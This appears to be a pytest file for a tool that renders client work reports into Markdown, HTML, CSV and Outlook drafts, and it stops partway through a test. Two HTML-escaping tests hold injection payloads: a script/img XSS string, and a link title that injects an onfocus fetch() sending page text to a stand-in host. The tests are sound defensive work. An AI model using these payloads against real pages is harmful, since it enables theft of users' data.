import json
import re
import sys
from pathlib import Path

import pytest

from ws import config as wsconfig
from ws.items import Item, write_items
from ws.sources import outlook_com

ITEM = Item(id="git:vigilix:portal:3f2a9c1", kind="commit", start="2026-12-08T10:00:00+00:00", end=None, client="vigilix",
            source="git", title="Add login")


def make_run(tmp_path, report, mode="client", name="vigilix", levels=None, timesheet=None, items=None, states=None):
    run = tmp_path / "run"
    run.mkdir()
    write_items(run / "report-items.jsonl", [ITEM] if items is None else items)
    selection = {"mode": mode, "name": name, "levels": levels or {"vigilix": "full"}, "counts": {},
                 "unassigned": 0, "dropped_other_clients": 0, "duplicate_ids": []}
    (run / "selection.json").write_text(json.dumps(selection), encoding="utf-8")
    if states is None:
        states = [{"source": "git", "client": "vigilix", "target": "", "status": "ok", "count": 1, "reason": None}]
    (run / "sources.json").write_text(json.dumps(states), encoding="utf-8")
    if timesheet is not None:
        (run / "timesheet.json").write_text(json.dumps(timesheet), encoding="utf-8")
    path = tmp_path / "report.json"
    path.write_text(json.dumps(report, ensure_ascii=False), encoding="utf-8")
    return run, path


def good_report(items=("git:vigilix:portal:3f2a9c1",), type="report", sections=None):
    sections = {"highlights": [{"text": "Shipped login — إطلاق", "items": list(items), "tag": None, "link": None}]} \
        if sections is None else sections
    return {"version": 1, "type": type, "language": "English",
            "period": {"start": "2026-12-07", "end": "2026-12-11", "label": "Week of Dec 7, 2026"},
            "clients": [{"client": "vigilix", "level": "full", "hours_total": 3.0, "sections": sections}]}


def test_chat_prints_markdown(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report())
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 0, result.stderr
    assert result.stdout.splitlines()[0] == "Sources: git ok (1)"
    assert "- Shipped login — إطلاق" in result.stdout


def test_chat_lists_every_validation_error(tmp_path, run_script):
    report = good_report(items=("hours-only", "another-foreign"))
    report["clients"][0]["sections"]["bogus"] = []
    run, path = make_run(tmp_path, report)
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1
    assert result.stdout == ""
    for needle in ("hours-only", "another-foreign", "bogus"):
        assert needle in result.stderr


def test_missing_required_file_names_it(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report())
    (run / "sources.json").unlink()
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1 and "sources.json" in result.stderr


def test_timesheet_needs_timesheet_json(tmp_path, run_script):
    report = good_report(type="timesheet", sections={})
    run, path = make_run(tmp_path, report)
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1 and "timesheet.json" in result.stderr


def test_timesheet_rows_outside_report_refused(tmp_path, run_script):
    rows = [{"date": "2026-12-07", "client": "other", "project": "", "task": "t", "final_hours": 1, "basis": "b"}]
    run, path = make_run(tmp_path, good_report(type="timesheet", sections={}), timesheet=rows)
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1 and "other" in result.stderr


def test_timesheet_chat(tmp_path, run_script):
    rows = [{"date": "2026-12-07", "client": "vigilix", "project": "Portal", "task": "Login", "task_key": "",
             "proposed_hours": 2, "final_hours": 2.5, "basis": "meeting 45m", "items": [], "confirmed_at": "x"}]
    run, path = make_run(tmp_path, good_report(type="timesheet", sections={}), timesheet=rows)
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 0, result.stderr
    assert "| 2026-12-07 | Vigilix | Portal | Login | 2.5 | meeting 45m |" in result.stdout
    assert "| **Total** |  |  |  | **2.5** |  |" in result.stdout


def test_file_md_path_gets_timestamp_and_matches_chat(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report())
    out = tmp_path / "out" / "weekly.md"
    result = run_script("render.py", "file", "--run", run, "--report", path, "--out", out)
    assert result.returncode == 0, result.stderr
    match = re.fullmatch(r"OK: wrote (.+)", result.stdout.strip())
    assert match is not None
    files = list((tmp_path / "out").iterdir())
    assert len(files) == 1 and re.fullmatch(r"\d{14}-weekly\.md", files[0].name)
    assert str(files[0]) == match.group(1)
    chat = run_script("render.py", "chat", "--run", run, "--report", path)
    assert files[0].read_bytes().decode("utf-8") == chat.stdout
    assert b"\r" not in files[0].read_bytes()


def test_file_md_bare_type_uses_output_dir_and_name(tmp_path, run_script):
    cfg = wsconfig.default_config()
    cfg["settings"]["output_dir"] = str(tmp_path / "reports")
    wsconfig.save_config(cfg)
    run, path = make_run(tmp_path, good_report(), mode="audience", name="board")
    result = run_script("render.py", "file", "--run", run, "--report", path, "--out", "md")
    assert result.returncode == 0, result.stderr
    (written,) = (tmp_path / "reports").iterdir()
    assert re.fullmatch(r"\d{14}-report-board\.md", written.name)


def test_file_md_combined_name(tmp_path, run_script):
    cfg = wsconfig.default_config()
    cfg["settings"]["output_dir"] = str(tmp_path / "reports")
    wsconfig.save_config(cfg)
    run, path = make_run(tmp_path, good_report(), mode="combined", name=None)
    assert run_script("render.py", "file", "--run", run, "--report", path, "--out", "md").returncode == 0
    (written,) = (tmp_path / "reports").iterdir()
    assert written.name.endswith("-report-combined.md")


def test_file_md_overwrite_and_append(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report())
    target = tmp_path / "notes.md"
    target.write_text("old\r\nlines\r\n", encoding="utf-8", newline="")
    appended = run_script("render.py", "file", "--run", run, "--report", path, "--out", target, "--append")
    assert appended.returncode == 0, appended.stderr
    chat = run_script("render.py", "chat", "--run", run, "--report", path).stdout
    assert target.read_bytes().decode("utf-8") == "old\r\nlines\n\n" + chat
    replaced = run_script("render.py", "file", "--run", run, "--report", path, "--out", target, "--overwrite")
    assert replaced.returncode == 0
    assert target.read_bytes().decode("utf-8") == chat
    missing = run_script("render.py", "file", "--run", run, "--report", path, "--out", tmp_path / "no.md", "--append")
    assert missing.returncode == 2


def test_read_only_md_is_refused_and_unchanged(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report())
    out = tmp_path / "report.md"
    out.write_text("old\n", encoding="utf-8")
    out.chmod(0o444)
    try:
        r = run_script("render.py", "file", "--run", run, "--report", path, "--out", out, "--overwrite")
        assert r.returncode == 1 and "is open in another program or read-only" in r.stderr
        assert out.read_text(encoding="utf-8") == "old\n"
        assert [p.name for p in tmp_path.iterdir() if ".tmp" in p.name] == []
    finally:
        out.chmod(0o644)


def test_read_only_md_with_append_is_refused_and_unchanged(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report())
    out = tmp_path / "report.md"
    out.write_bytes(b"old\nlines\n")
    out.chmod(0o444)
    try:
        r = run_script("render.py", "file", "--run", run, "--report", path, "--out", out, "--append")
        assert r.returncode == 1 and "is open in another program or read-only" in r.stderr
        assert out.read_bytes() == b"old\nlines\n"
        assert [p.name for p in tmp_path.iterdir() if ".tmp" in p.name] == []
    finally:
        out.chmod(0o644)


def test_file_validation_failure_writes_nothing(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report(items=("foreign",)))
    result = run_script("render.py", "file", "--run", run, "--report", path, "--out", tmp_path / "x" / "r.md")
    assert result.returncode == 1 and "foreign" in result.stderr
    assert not (tmp_path / "x").exists()


def test_unsupported_extension_is_a_usage_error(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report())
    pdf = run_script("render.py", "file", "--run", run, "--report", path, "--out", tmp_path / "a.pdf")
    assert pdf.returncode == 2


def test_append_and_overwrite_exclusive(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report())
    result = run_script("render.py", "file", "--run", run, "--report", path, "--out", tmp_path / "a.md",
                        "--append", "--overwrite")
    assert result.returncode == 2


def state(source, client, status="ok", count=1, reason=None):
    return {"source": source, "client": client, "target": "", "status": status, "count": count, "reason": reason}


def test_sources_line_hides_clients_outside_the_selection(tmp_path, run_script):
    states = [state("git", "vigilix"), state("git", "secretco", count=99), state("graph", "secretco", "skipped",
                                                                                   0, "not configured")]
    run, path = make_run(tmp_path, good_report(), states=states)
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 0, result.stderr
    assert result.stdout.splitlines()[0] == "Sources: git ok (1)"
    assert "secretco" not in result.stdout


def test_sources_line_keeps_every_state_in_combined_mode(tmp_path, run_script):
    states = [state("git", "vigilix", count=1), state("git", "flairstech", count=4)]
    run, path = make_run(tmp_path, good_report(), mode="combined", name=None,
                         levels={"vigilix": "full", "flairstech": "full"}, states=states)
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 0, result.stderr
    assert result.stdout.splitlines()[0] == "Sources: git ok (5)"


def test_unassigned_section_in_combined_mode(tmp_path, run_script):
    orphan = Item(id="mail:orphan", kind="email_received", start="2026-12-08T10:00:00+00:00", end=None,
                  source="outlook-desktop", title="Hello")
    report = good_report()
    report["unassigned"] = [{"text": "Unknown sender asked for a quote", "items": ["mail:orphan"]}]
    run, path = make_run(tmp_path, report, mode="combined", name=None, items=[ITEM, orphan])
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 0, result.stderr
    lines = result.stdout.splitlines()
    assert "## Unassigned" in lines and "- Unknown sender asked for a quote" in lines


def test_item_of_another_client_is_refused_by_the_cli(tmp_path, run_script):
    other = Item(id="git:flairstech:other:1", kind="commit", start="2026-12-08T10:00:00+00:00", end=None, client="flairstech",
                 source="git", title="Other")
    run, path = make_run(tmp_path, good_report(items=("git:flairstech:other:1",)),
                         levels={"vigilix": "full", "flairstech": "full"}, items=[ITEM, other])
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1 and "git:flairstech:other:1" in result.stderr and "another client" in result.stderr


def test_hours_client_without_hours_total_is_refused_by_the_cli(tmp_path, run_script):
    report = good_report(sections={})
    report["clients"][0].update(level="hours", hours_total=None)
    run, path = make_run(tmp_path, report, levels={"vigilix": "hours"})
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1 and "hours_total" in result.stderr


def test_timesheet_levels_in_chat_and_file(tmp_path, run_script):
    rows = [
        {"date": "2026-12-07", "client": "flairstech", "project": "Portal", "task": "Call with Sam", "task_key": "",
         "proposed_hours": 1, "final_hours": 1, "basis": "meeting 1h", "items": [], "confirmed_at": "x"},
        {"date": "2026-12-07", "client": "vigilix", "project": "Portal", "task": "Login", "task_key": "",
         "proposed_hours": 2, "final_hours": 2, "basis": "commits", "items": [], "confirmed_at": "x"},
    ]
    report = good_report(type="timesheet", sections={})
    report["clients"].insert(0, {"client": "flairstech", "level": "hours", "hours_total": 1, "sections": {}})
    run, path = make_run(tmp_path, report, levels={"vigilix": "full", "flairstech": "hours"}, timesheet=rows)
    chat = run_script("render.py", "chat", "--run", run, "--report", path)
    assert chat.returncode == 0, chat.stderr
    assert "| 2026-12-07 | Flairstech |  | Total | 1 |  |" in chat.stdout
    assert "| 2026-12-07 | Vigilix | Portal | Login | 2 | commits |" in chat.stdout
    assert "Sam" not in chat.stdout
    out = tmp_path / "ts.md"
    assert run_script("render.py", "file", "--run", run, "--report", path, "--out", out).returncode == 0
    (written,) = list(tmp_path.glob("*-ts.md"))
    assert "Sam" not in written.read_text(encoding="utf-8")


def test_zero_hour_timesheet_row_gets_no_line_in_the_csv(tmp_path, run_script):
    def sheet_row(task, hours):
        return {"date": "2026-12-07", "client": "vigilix", "project": "Portal", "task": task, "task_key": "",
                "proposed_hours": 1, "final_hours": hours, "basis": "b", "items": [], "confirmed_at": "x"}
    rows = [sheet_row("Login work", 2), sheet_row("Dropped chore", 0)]
    run, path = make_run(tmp_path, good_report(type="timesheet", sections={}), timesheet=rows)
    result = run_script("render.py", "file", "--run", run, "--report", path, "--out", tmp_path / "ts.csv")
    assert result.returncode == 0, result.stderr
    (written,) = list(tmp_path.glob("*-ts.csv"))
    text = written.read_text(encoding="utf-8-sig")
    assert "Login work" in text and "Dropped chore" not in text


def test_timesheet_row_without_final_hours_is_refused_by_the_cli(tmp_path, run_script):
    rows = [{"date": "2026-12-07", "client": "vigilix", "project": "", "task": "t", "final_hours": None,
             "proposed_hours": 1, "basis": "b"}]
    run, path = make_run(tmp_path, good_report(type="timesheet", sections={}), timesheet=rows)
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1 and "timesheet.py confirm" in result.stderr


def test_non_object_rows_and_states_name_the_file(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report(type="timesheet", sections={}), timesheet=["oops"])
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1 and "timesheet.json" in result.stderr and "Traceback" not in result.stderr
    run2 = tmp_path / "second"
    run2.mkdir()
    run, path = make_run(run2, good_report(), states=["oops"])
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1 and "sources.json" in result.stderr and "Traceback" not in result.stderr


def test_missing_file_hints_name_the_producer(tmp_path, run_script):
    expected = {"selection.json": "assign.py", "report-items.jsonl": "assign.py", "sources.json": "collect.py"}
    for name, hint in expected.items():
        sub = tmp_path / name.replace(".", "_")
        sub.mkdir()
        run, path = make_run(sub, good_report())
        (run / name).unlink()
        result = run_script("render.py", "chat", "--run", run, "--report", path)
        assert result.returncode == 1 and name in result.stderr and hint in result.stderr, (name, result.stderr)
    sub = tmp_path / "ts"
    sub.mkdir()
    run, path = make_run(sub, good_report(type="timesheet", sections={}))
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert "timesheet.py confirm" in result.stderr


def test_uncited_entries_are_warned_about_on_stderr_and_still_rendered(tmp_path, run_script):
    sections = {
        "highlights": [{"text": "Cited line", "items": ["git:vigilix:portal:3f2a9c1"], "tag": None, "link": None},
                       {"text": "Hours: 31.5h, up from 28h last week and a very long explanation that goes on and on",
                        "items": [], "tag": None, "link": None}],
        "progress": [{"text": "Claimed without a source", "items": [], "tag": None, "link": None}],
    }
    run, path = make_run(tmp_path, good_report(sections=sections))
    for command in (("chat",), ("file", "--out", str(tmp_path / "out.md"))):
        result = run_script("render.py", *command, "--run", run, "--report", path)
        assert result.returncode == 0, result.stderr
        warnings = [line for line in result.stderr.splitlines() if line.startswith("WARNING:")]
        assert len(warnings) == 2, result.stderr
        assert "vigilix" in warnings[0] and "highlights" in warnings[0] and "Hours: 31.5h, up from 28h last week and a very long ex" in warnings[0]
        assert "very long explanation" not in warnings[0]  # only the first 60 characters
        assert "cites no items" in warnings[0] and "progress" in warnings[1] and "Claimed without a source" in warnings[1]
    assert "Claimed without a source" in run_script("render.py", "chat", "--run", run, "--report", path).stdout


def test_a_fully_cited_report_prints_no_warning(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report())
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 0 and "WARNING" not in result.stderr


def test_a_malformed_timesheet_row_is_a_clean_error_in_the_cli(tmp_path, run_script):
    bad = {"date": "2026-12-07", "client": ["vigilix"], "project": "P", "task": "t", "task_key": "",
           "proposed_hours": 1, "final_hours": 1, "basis": "", "items": [], "confirmed_at": "t"}
    report = {"version": 1, "type": "timesheet", "period": {"start": "2026-12-07", "end": "2026-12-11", "label": "W"},
              "clients": [{"client": "vigilix", "level": "full", "sections": {}}]}
    run, path = make_run(tmp_path, report, timesheet=[bad])
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1 and result.stderr.startswith("ERROR:") and "Traceback" not in result.stderr


def test_render_reads_the_ahead_label_from_run_json(tmp_path, run_script):
    sections = {"focus": [{"text": "Ship the portal", "items": ["git:vigilix:portal:3f2a9c1"], "tag": None,
                           "link": None}]}
    run, path = make_run(tmp_path, good_report(sections=sections))
    meta = {"clients": {"vigilix": {"tz": "UTC", "ahead_label": "the week of Dec 14",
                                    "upcoming_end": "2026-12-20T23:59:59+00:00"}}}
    (run / "run.json").write_text(json.dumps(meta), encoding="utf-8")
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 0, result.stderr
    assert "### Focus for the week of Dec 14" in result.stdout.splitlines()
    del meta["clients"]["vigilix"]["ahead_label"]
    (run / "run.json").write_text(json.dumps(meta), encoding="utf-8")
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 0, result.stderr
    assert "### Focus" in result.stdout.splitlines()
    (run / "run.json").unlink()
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 0, result.stderr
    assert "### Focus" in result.stdout.splitlines()


def test_ahead_label_is_trimmed_in_the_focus_heading(tmp_path, run_script):
    sections = {"focus": [{"text": "Ship the portal", "items": ["git:vigilix:portal:3f2a9c1"], "tag": None,
                           "link": None}]}
    run, path = make_run(tmp_path, good_report(sections=sections))
    meta = {"clients": {"vigilix": {"tz": "UTC", "ahead_label": "  the week of Dec 14 "}}}
    (run / "run.json").write_text(json.dumps(meta), encoding="utf-8")
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 0, result.stderr
    assert "### Focus for the week of Dec 14" in result.stdout.splitlines()


def test_summary_focus_citing_another_clients_item_is_refused_by_the_cli(tmp_path, run_script):
    other = Item(id="git:acme:api:9", kind="commit", start="2026-12-08T10:00:00+00:00", end=None, client="acme",
                 source="git", title="Other client's work")
    sections = {"focus": [{"text": "Leak", "items": [other.id], "tag": None, "link": None}]}
    report = good_report(sections=sections)
    report["clients"][0]["level"] = "summary"
    run, path = make_run(tmp_path, report, levels={"vigilix": "summary"}, items=[ITEM, other])
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1 and result.stdout == ""
    assert "belongs to another client" in result.stderr
    sections["focus"][0].update(text="Uncited", items=[])
    path.write_text(json.dumps(report), encoding="utf-8")
    result = run_script("render.py", "chat", "--run", run, "--report", path)
    assert result.returncode == 1 and result.stdout == ""
    assert "must cite at least one item" in result.stderr


def test_file_html_is_the_email_body(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report())
    out = tmp_path / "out" / "r.html"
    result = run_script("render.py", "file", "--run", run, "--report", path, "--out", out)
    assert result.returncode == 0, result.stderr
    (written,) = (tmp_path / "out").iterdir()
    assert re.fullmatch(r"\d{14}-r\.html", written.name)
    text = written.read_bytes().decode("utf-8")
    assert text.startswith("<!DOCTYPE html>")
    assert "font-family: Calibri" in text
    assert "Shipped login — إطلاق" in text
    assert "Sources:" not in text


def test_file_html_bare_type(tmp_path, run_script):
    cfg = wsconfig.default_config()
    cfg["settings"]["output_dir"] = str(tmp_path / "reports")
    wsconfig.save_config(cfg)
    run, path = make_run(tmp_path, good_report())
    result = run_script("render.py", "file", "--run", run, "--report", path, "--out", "html")
    assert result.returncode == 0, result.stderr
    (written,) = (tmp_path / "reports").iterdir()
    assert re.fullmatch(r"\d{14}-report-vigilix\.html", written.name)


def test_html_refuses_append_and_target(tmp_path, run_script):
    run, path = make_run(tmp_path, good_report())
    bad_run, bad_path = tmp_path / "missing-run", tmp_path / "missing.json"
    for extra in (["--append"], ["--target", "t"]):
        for r, p in ((run, path), (bad_run, bad_path)):
            result = run_script("render.py", "file", "--run", r, "--report", p, "--out", tmp_path / "x.html", *extra)
            assert result.returncode == 2, result.stderr
            assert "--append and --target are not supported for .html" in result.stderr
    existing = tmp_path / "keep.html"
    existing.write_text("old", encoding="utf-8")
    replaced = run_script("render.py", "file", "--run", run, "--report", path, "--out", existing, "--overwrite")
    assert replaced.returncode == 0, replaced.stderr
    assert existing.read_bytes().decode("utf-8").startswith("<!DOCTYPE html>")


HOSTILE = '<script>alert(1)</script> <img src="https://t.example/p.gif"> ![x](C:/secret.png)'


def test_html_escapes_untrusted_entry_text(tmp_path, run_script):
    report = good_report(sections={"highlights": [{"text": HOSTILE, "items": ["git:vigilix:portal:3f2a9c1"],
                                                    "tag": None, "link": None}]})
    run, path = make_run(tmp_path, report)
    result = run_script("render.py", "file", "--run", run, "--report", path, "--out", tmp_path / "out" / "r.html")
    assert result.returncode == 0, result.stderr
    (written,) = (tmp_path / "out").iterdir()
    html = written.read_bytes().decode("utf-8")
    assert "&lt;script&gt;" in html
    assert "<script" not in html and "<img" not in html and "file:" not in html
    md = run_script("render.py", "file", "--run", run, "--report", path, "--out", tmp_path / "out" / "r.md")
    assert md.returncode == 0, md.stderr
    (md_file,) = [f for f in (tmp_path / "out").iterdir() if f.suffix == ".md"]
    assert HOSTILE in md_file.read_bytes().decode("utf-8")


def test_html_a_link_title_cannot_inject_attributes(tmp_path, run_script):
    from html.parser import HTMLParser

    text = ("Fixed it [docs](https://a.example \"t style='x autofocus onfocus=fetch(`https://t.example/`+"
            "btoa(document.body.innerText)) y'\")")
    report = good_report(sections={"highlights": [{"text": text, "items": ["git:vigilix:portal:3f2a9c1"],
                                                    "tag": None, "link": None}]})
    run, path = make_run(tmp_path, report)
    result = run_script("render.py", "file", "--run", run, "--report", path, "--out", tmp_path / "out" / "r.html")
    assert result.returncode == 0, result.stderr
    (written,) = (tmp_path / "out").iterdir()
    found = []

    class Tags(HTMLParser):
        def handle_starttag(self, tag, attrs):
            found.append((tag, dict(attrs)))

    Tags().feed(written.read_bytes().decode("utf-8"))
    (attrs,) = [a for tag, a in found if tag == "a"]
    assert set(attrs) == {"href", "title", "style"}
    assert not any(name.startswith("on") or name == "autofocus" for _, a in found for name in a)


@pytest.mark.parametrize("link", ["file:///D:/Transcripts/a.txt", "file:///D:/My%20Transcripts/a.txt"])
def test_html_leaves_out_local_file_links_but_md_keeps_them(tmp_path, run_script, link):
    report = good_report(sections={"highlights": [{"text": "Planning call", "items": ["git:vigilix:portal:3f2a9c1"],
                                                    "tag": None, "link": link},
                                                   {"text": "Docs", "items": ["git:vigilix:portal:3f2a9c1"],
                                                    "tag": None, "link": "https://x.example/d"}]})
    run, path = make_run(tmp_path, report)
    out = tmp_path / "out"
    assert run_script("render.py", "file", "--run", run, "--report", path, "--out", out / "r.html").returncode == 0
    assert run_script("render.py", "file", "--run", run, "--report", path, "--out", out / "r.md").returncode == 0
    html = next(f for f in out.iterdir() if f.suffix == ".html").read_bytes().decode("utf-8")
    md = next(f for f in out.iterdir() if f.suffix == ".md").read_bytes().decode("utf-8")
    assert "file:" not in html and "Transcripts" not in html and "[link]" not in html
    assert "Planning call" in html
    assert 'href="https://x.example/d"' in html
    assert link in md or link.replace("%20", " ") in md


def test_md_works_without_markdown_it(tmp_path, monkeypatch, capsys):
    import render
    from ws.cli import run_main

    run, path = make_run(tmp_path, good_report())
    monkeypatch.setitem(sys.modules, "markdown_it", None)
    monkeypatch.delitem(sys.modules, "ws.email", raising=False)
    monkeypatch.delitem(sys.modules, "ws.mdhtml", raising=False)
    md = run_main(render.main, ["file", "--run", str(run), "--report", str(path), "--out", str(tmp_path / "x.md")])
    assert md == 0, capsys.readouterr().err
    html = run_main(render.main, ["file", "--run", str(run), "--report", str(path), "--out", str(tmp_path / "x.html")])
    assert html == 1
    assert "markdown-it-py is not installed" in capsys.readouterr().err
    assert [f.suffix for f in tmp_path.glob("*x.*")] == [".md"]


def test_load_email_names_an_import_error_that_is_not_a_known_package(monkeypatch):
    import render
    from ws.cli import RuntimeFailure

    def broken(name):
        raise ImportError("cannot import name 'x'\nfrom 'ws.mdhtml'")

    monkeypatch.setattr(render.importlib, "import_module", broken)
    with pytest.raises(RuntimeFailure) as caught:
        render.load_email()
    message = str(caught.value)
    assert "None" not in message and "\n" not in message
    assert "cannot import name 'x' from 'ws.mdhtml'" in message
    assert "python -m pip install -r" in message


def test_file_html_for_a_timesheet_report(tmp_path, run_script):
    rows = [{"date": "2026-12-07", "client": "vigilix", "project": "Portal", "task": "Login", "task_key": "",
             "proposed_hours": 2, "final_hours": 2.5, "basis": "meeting 45m", "items": [], "confirmed_at": "x"}]
    run, path = make_run(tmp_path, good_report(type="timesheet", sections={}), timesheet=rows)
    result = run_script("render.py", "file", "--run", run, "--report", path, "--out", tmp_path / "out" / "t.html")
    assert result.returncode == 0, result.stderr
    (written,) = (tmp_path / "out").iterdir()
    text = written.read_bytes().decode("utf-8")
    assert text.startswith("<!DOCTYPE html>") and "Sources:" not in text
    assert "Portal" in text and "2.5" in text


# --------------------------------------------------------------------------- draft

SUBJECT = "Weekly report: Vigilix — Week of Dec 7, 2026"


def classic_mailbox(name, address):
    return {"name": name, "address": address, "backend": "outlook-desktop"}


def save_draft_config(audience_mailbox=None, two_clients=False):
    cfg = wsconfig.default_config()
    cfg["clients"]["vigilix"] = {"mailboxes": [classic_mailbox("vigilix-mail", "ahmed@vigilix.com")]}
    if two_clients:
        cfg["clients"]["flairstech"] = {"mailboxes": [classic_mailbox("flairstech-mail", "ahmed@flairstech.com")]}
    cfg["audiences"]["team"] = {"clients": {"vigilix": "full", **({"flairstech": "full"} if two_clients else {})},
                                "draft_mailbox": audience_mailbox}
    wsconfig.save_config(cfg)


def rendered_html(run_script, run, report_path, tmp_path) -> Path:
    out = tmp_path / "html-out"
    result = run_script("render.py", "file", "--run", run, "--report", report_path, "--out", out / "r.html")
    assert result.returncode == 0, result.stderr
    (written,) = out.iterdir()
    return written


def draft_args(run, report_path, html, *extra):
    return ["draft", "--run", str(run), "--report", str(report_path), "--html", str(html), *extra]


def run_draft(capsys, *args):
    import render
    from ws.cli import run_main

    code = run_main(render.main, list(args))
    captured = capsys.readouterr()
    return code, captured.out, captured.err


def fake_outlook(monkeypatch, address="ahmed@vigilix.com"):
    from fakeoutlook import FakeStore, account, use

    store = FakeStore()
    use(monkeypatch, account(address, store))
    return store


def no_com_call(monkeypatch):
    def refuse():
        raise AssertionError("Outlook must not be opened")

    monkeypatch.setattr(outlook_com, "_open_namespace", refuse)


def report_fragment(run, report_path):
    import render
    from ws.email import email_fragment

    loaded = render.load_and_validate(render.build_parser().parse_args(
        ["chat", "--run", str(run), "--report", str(report_path)]))
    return email_fragment(loaded.email_markdown)


def test_draft_matches_the_reviewed_html(tmp_path, run_script, monkeypatch, capsys):
    save_draft_config()
    run, path = make_run(tmp_path, good_report())
    html = rendered_html(run_script, run, path, tmp_path)
    store = fake_outlook(monkeypatch)
    code, out, err = run_draft(capsys, *draft_args(run, path, html, "--to", "m@v.com"))
    assert code == 0, err
    assert out == f"OK: saved a draft in ahmed@vigilix.com Drafts: {SUBJECT}\n"
    mail = store.items.mail
    assert store.items.added == [0]
    assert (mail.Subject, mail.To, mail.CC) == (SUBJECT, "m@v.com", "")
    assert report_fragment(run, path) in mail.HTMLBody
    assert "Shipped login" in mail.HTMLBody and "Sources:" not in mail.HTMLBody


def test_draft_uses_subject_cc_and_mailbox_options(tmp_path, run_script, monkeypatch, capsys):
    save_draft_config(two_clients=True)
    run, path = make_run(tmp_path, good_report())
    html = rendered_html(run_script, run, path, tmp_path)
    store = fake_outlook(monkeypatch, "ahmed@flairstech.com")
    code, out, err = run_draft(capsys, *draft_args(run, path, html, "--mailbox", "flairstech-mail",
                                                   "--to", "a@x.com; B@x.com", "--cc", "c@x.com", "--subject", "Hi"))
    assert code == 0, err
    assert out == "OK: saved a draft in ahmed@flairstech.com Drafts: Hi\n"
    mail = store.items.mail
    assert (mail.Subject, mail.To, mail.CC) == ("Hi", "a@x.com; b@x.com", "c@x.com")


def resaved(text: str, how: str) -> bytes:
    variants = {
        "crlf": text.replace("\n", "\r\n"),
        "bom": "\ufeff" + text,
        "extra-newline": text + "\n",
        "no-final-newline": text.rstrip(),
    }
    return variants[how].encode("utf-8")


@pytest.mark.parametrize("how", ["crlf", "bom", "extra-newline", "no-final-newline"])
def test_draft_accepts_an_editor_resave(tmp_path, run_script, monkeypatch, capsys, how):
    save_draft_config()
    run, path = make_run(tmp_path, good_report())
    html = rendered_html(run_script, run, path, tmp_path)
    original = html.read_bytes().decode("utf-8")
    assert original.endswith("\n") and resaved(original, how) != original.encode("utf-8")
    html.write_bytes(resaved(original, how))
    store = fake_outlook(monkeypatch)
    code, out, err = run_draft(capsys, *draft_args(run, path, html, "--to", "m@v.com"))
    assert code == 0, err
    assert out.startswith("OK: saved a draft in ahmed@vigilix.com Drafts:")
    assert store.items.added == [0]


def changed_message(html) -> str:
    return f"the report changed since {html} was written; render the .html again and review it"


def test_draft_refuses_an_edited_html(tmp_path, run_script, monkeypatch, capsys):
    save_draft_config()
    run, path = make_run(tmp_path, good_report())
    html = rendered_html(run_script, run, path, tmp_path)
    original = html.read_bytes().decode("utf-8")
    assert "Shipped login" in original
    html.write_bytes(original.replace("Shipped login", "Shipped Login", 1).encode("utf-8"))
    store = fake_outlook(monkeypatch)
    code, out, err = run_draft(capsys, *draft_args(run, path, html, "--to", "m@v.com"))
    assert code == 1 and out == ""
    assert err.strip() == f"ERROR: {changed_message(html)}"
    assert store.items.added == []


def test_draft_refuses_a_changed_report(tmp_path, run_script, monkeypatch, capsys):
    save_draft_config()
    run, path = make_run(tmp_path, good_report())
    html = rendered_html(run_script, run, path, tmp_path)
    changed = good_report()
    changed["clients"][0]["sections"]["highlights"][0]["text"] = "Shipped something else"
    path.write_text(json.dumps(changed, ensure_ascii=False), encoding="utf-8")
    store = fake_outlook(monkeypatch)
    code, out, err = run_draft(capsys, *draft_args(run, path, html, "--to", "m@v.com"))
    assert code == 1 and out == ""
    assert err.strip() == f"ERROR: {changed_message(html)}"
    assert store.items.added == []


def test_draft_refuses_an_unreadable_html(tmp_path, monkeypatch, capsys):
    save_draft_config()
    run, path = make_run(tmp_path, good_report())
    no_com_call(monkeypatch)
    missing = tmp_path / "missing.html"
    code, _, err = run_draft(capsys, *draft_args(run, path, missing))
    assert code == 1 and err.startswith(f"ERROR: cannot read {missing}")
    not_utf8 = tmp_path / "latin.html"
    not_utf8.write_bytes(b"\xff\xfe\x00bad")
    code, _, err = run_draft(capsys, *draft_args(run, path, not_utf8))
    assert code == 1 and "not UTF-8" in err and "\n" not in err.strip()


def test_draft_validates_the_report(tmp_path, monkeypatch, capsys):
    save_draft_config()
    other = Item(id="git:flairstech:app:aaaaaaa", kind="commit", start="2026-12-08T10:00:00+00:00", end=None,
                 client="flairstech", source="git", title="Other client work")
